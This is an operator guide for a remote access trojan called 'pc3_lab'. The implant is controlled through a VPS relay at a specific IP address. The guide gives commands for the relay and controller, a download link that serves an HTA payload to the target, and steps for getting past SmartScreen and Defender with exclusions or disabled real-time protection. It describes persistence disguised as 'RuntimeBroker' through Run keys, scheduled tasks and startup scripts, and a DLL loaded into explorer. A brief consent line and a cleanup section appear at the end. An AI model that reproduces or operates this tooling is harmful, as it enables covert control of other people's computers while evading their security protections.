# pc3_lab — Operator Guide (short)

**VPS_IP = 168.144.65.68** (change if your VPS changes)

Architecture:
- Target → VPS: HTTP 8080 (loader/dll download) and TCP 9000 (pairing).
- Controller → VPS: TCP 9000 (pairing).
- Target only connects **outbound**. Controller IP is never exposed to target.

---

## 1. Cheat sheet — the 4 things you need to remember

```text
Relay start (VPS):      cd /root/pc3 && nohup ./pc3_relay_linux > relay.log 2>&1 &
Relay check (VPS):      tail -n 20 /root/pc3/relay.log
Controller Windows:     pc3_ctrl.exe 168.144.65.68 9000
Controller Python/Mac:  python3 -u pc3_ctrl.py 168.144.65.68 9000
Target link:            http://168.144.65.68:8080/dl?c=CODE
```

`CODE` is the 6-character SESSION CODE printed by the Controller.

---

## 2. Relay (VPS — Linux)

### Start / restart
SSH to VPS:

```bash
ssh root@168.144.65.68
cd /root/pc3
pkill -f pc3_relay_linux || true
chmod +x pc3_relay_linux
nohup ./pc3_relay_linux > relay.log 2>&1 &
sleep 1
cat relay.log
```

Must show:
```text
HTTP listening on :8080
relay tcp :9000  http :8080
```

### Check from PC 1
```powershell
Test-NetConnection 168.144.65.68 -Port 9000
Test-NetConnection 168.144.65.68 -Port 8080
ssh root@168.144.65.68 "tail -n 20 /root/pc3/relay.log"
```

Both ports must show `TcpTestSucceeded : True`.

### Stop relay
```bash
ssh root@168.144.65.68 "pkill -f pc3_relay_linux"
```

---

## 3. Controller

### Windows — portable exe
From GitHub release or local build:

```powershell
cd C:\Users\DELL\pc3_lab\controller\dist
.\pc3_ctrl.exe 168.144.65.68 9000
```

Or reconnect to an existing saved code:
```powershell
.\pc3_ctrl.exe 168.144.65.68 9000 HAPPUA
```

### Windows — Python source
```powershell
cd C:\Users\DELL\pc3_lab\controller
python -u pc3_ctrl.py 168.144.65.68 9000
```

### Mac
```bash
python3 -m pip install pillow
cd ~/pc3_lab/controller
python3 -u pc3_ctrl.py 168.144.65.68 9000
```

The Controller prints:
```text
SESSION CODE: XXXXXX
TARGET LINK:  http://168.144.65.68:8080/dl?c=XXXXXX
```

Close the Controller window to disconnect. The VPS relay keeps running.

---

## 4. Target (PC 2)

1. Keep target on any network.
2. Open Chrome/Edge and go to:
   ```text
   http://168.144.65.68:8080/dl?c=CODE
   ```
3. Download `pc3_lab.hta`.
4. Open it → **Open** → if SmartScreen: **More info → Run anyway**.
5. Wait 3–5 seconds. Target screen appears on Controller.

**First run on a new target (if Defender blocks):**
- Pause/disable real-time protection once, or
- Admin PowerShell:
  ```powershell
  Add-MpPreference -ExclusionPath "$env:TEMP\pc3"
  ```

**Auto-reconnect after reboot:** keep VPS relay running; start Controller with the same code:
```powershell
pc3_ctrl.exe 168.144.65.68 9000 CODE
```

---

## 5. Verify target is connected (VPS log)

```powershell
ssh root@168.144.65.68 "tail -n 20 /root/pc3/relay.log"
```

Expected:
```text
HTTP: GET /dl?c=CODE
HTTP: GET /pc3_lab.exe
HTTP: GET /pc3_lab.dll
RAT screen joined code CODE
RAT ctrl joined code CODE
CTRL screen joined code CODE
CTRL ctrl joined code CODE
```

---

## 6. Cleanup — remove everything from target (PC 2)

Run in **PowerShell on PC 2**. This removes only `pc3_lab` artifacts; it does not wipe personal data.

```powershell
taskkill /F /IM pc3s.exe 2>$null
taskkill /F /IM pc3_load.exe 2>$null
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v RuntimeBroker /f 2>$null
schtasks /delete /tn "UserTask" /f 2>$null
schtasks /delete /tn "RuntimeBrokerTask" /f 2>$null
schtasks /delete /tn "RuntimeBrokerElevated" /f 2>$null
Remove-Item "$env:TEMP\pc3" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Explorer\RuntimeBroker.exe" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Explorer\pc3_*.dll" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Explorer\code.txt" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Explorer\elev.txt" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\pc3boot.vbs" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\pc3.vbs" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:USERPROFILE\Downloads\pc3_lab.hta" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:USERPROFILE\Downloads\pc3_lab.exe" -Force -ErrorAction SilentlyContinue
Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue
Start-Process explorer.exe
```

Fast alternative for unloading the DLL: reboot PC 2 after removing the files/persistence.

Optional: remove Defender exclusion (if you added it):
```powershell
Remove-MpPreference -ExclusionPath "$env:TEMP\pc3" -ErrorAction SilentlyContinue
```
(Admin PowerShell required.)

After reboot or Explorer restart, verify cleanup:
```powershell
Get-Process explorer | Select-Object -ExpandProperty Modules | Where-Object { $_.FileName -like "*pc3*" }
```
Should print nothing.

---

## 7. Cleanup — Controller / source PC (PC 1)

1. Close the `pc3_lab controller` window (or press `Ctrl+C` in its PowerShell).
2. Stop the local Windows relay, if running:
   ```powershell
   taskkill /F /IM pc3_relay.exe 2>$null
   ```
3. Optional: remove the backup folder or project folder:
   ```powershell
   # Only if you no longer need local copies:
   # Remove-Item "C:\Users\DELL\pc3_lab_backup" -Recurse -Force
   ```

VPS relay: stop with:
```bash
ssh root@168.144.65.68 "pkill -f pc3_relay_linux"
```

---

## 8. Cleanup — VPS

SSH:
```bash
ssh root@168.144.65.68
pkill -f pc3_relay_linux || true
rm -rf /root/pc3
exit
```

---

## 9. Troubleshooting one-liners

**Controller blank:**
```powershell
ssh root@168.144.65.68 "tail -n 20 /root/pc3/relay.log"
```
- No `RAT joined` → target offline / link not opened / Defender blocked.
- `RAT joined` but no `CTRL joined` → controller started with wrong code or not connected to VPS.

**No `pc3_lab.exe` request in VPS log:**
Target blocked `.hta` or not opened. Re-open link and click **Open → More info → Run anyway**.

**Reboot persistence not reconnecting:**
```powershell
Get-Content "$env:TEMP\pc3\code.txt"
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v RuntimeBroker
schtasks /query /tn UserTask
```
All three should exist. Keep VPS relay running and start Controller with the same code.

**Kill target session quickly:**
On target:
```powershell
Stop-Process -Name explorer -Force; Start-Process explorer.exe
```
Then remove `%TEMP%\pc3` as in cleanup.

---

## 10. Scope limits (short)

- Medium-integrity user-mode RAT: cannot control elevated windows (Task Manager as admin, Admin CMD, UAC secure desktop).
- Kernel anti-cheat (Vanguard/EAC/BattlEye): out of scope for user mode; requires kernel or hardware.
- Defender first-install on a fully protected target may require a one-time exclusion for `%TEMP%\pc3` or temporarily turning off real-time protection.
- Target should be a controlled lab machine with consent.